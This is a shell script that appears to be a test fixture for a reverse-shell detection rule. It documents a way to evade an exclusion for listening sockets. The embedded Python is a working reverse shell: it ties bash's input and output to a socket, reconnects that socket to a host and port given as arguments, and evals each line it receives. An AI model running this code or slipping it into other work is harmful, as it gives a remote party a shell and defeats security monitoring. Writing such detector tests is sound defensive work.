#!/bin/sh
# @file listening-then-connected.sh
# @brief A shell is started on a socket that is listening, which is not a signal, and its parent then turns that same socket into a connection; the shell is caught at the first program it runs. Not every kernel lets the socket be connected.
# @author Santiago Caicedo
#
# source: docs/evasion.md, a way around the exclusion of listening sockets
# mode: reverse-tcp
# needs: python3 bash mkfifo
# expect: alert
# rule: R1
# severity: critical

dir=$(mktemp -d) || exit 1
mkfifo "$dir/gate" || exit 1
exec python3 -c 'import ctypes,os,signal,socket,struct,sys
host,port,gate=sys.argv[1],int(sys.argv[2]),sys.argv[3]
s=socket.socket();s.bind((host,0));s.listen(1)
child=os.fork()
if child==0:
    [os.dup2(s.fileno(),fd) for fd in (0,1,2)]
    os.execl("/bin/bash","bash","-c","read -r _ < \"$0\"; while read -r line; do eval \"$line\"; done",gate)
libc=ctypes.CDLL(None,use_errno=True)
unspec=struct.pack("H14x",socket.AF_UNSPEC)
libc.connect(s.fileno(),unspec,len(unspec))
try:
    s.connect((host,port))
except OSError:
    os.kill(child,signal.SIGKILL)
    sys.exit(77)
with open(gate,"w") as g:
    g.write("go\n")
os.wait()' "$1" "$2" "$dir/gate"
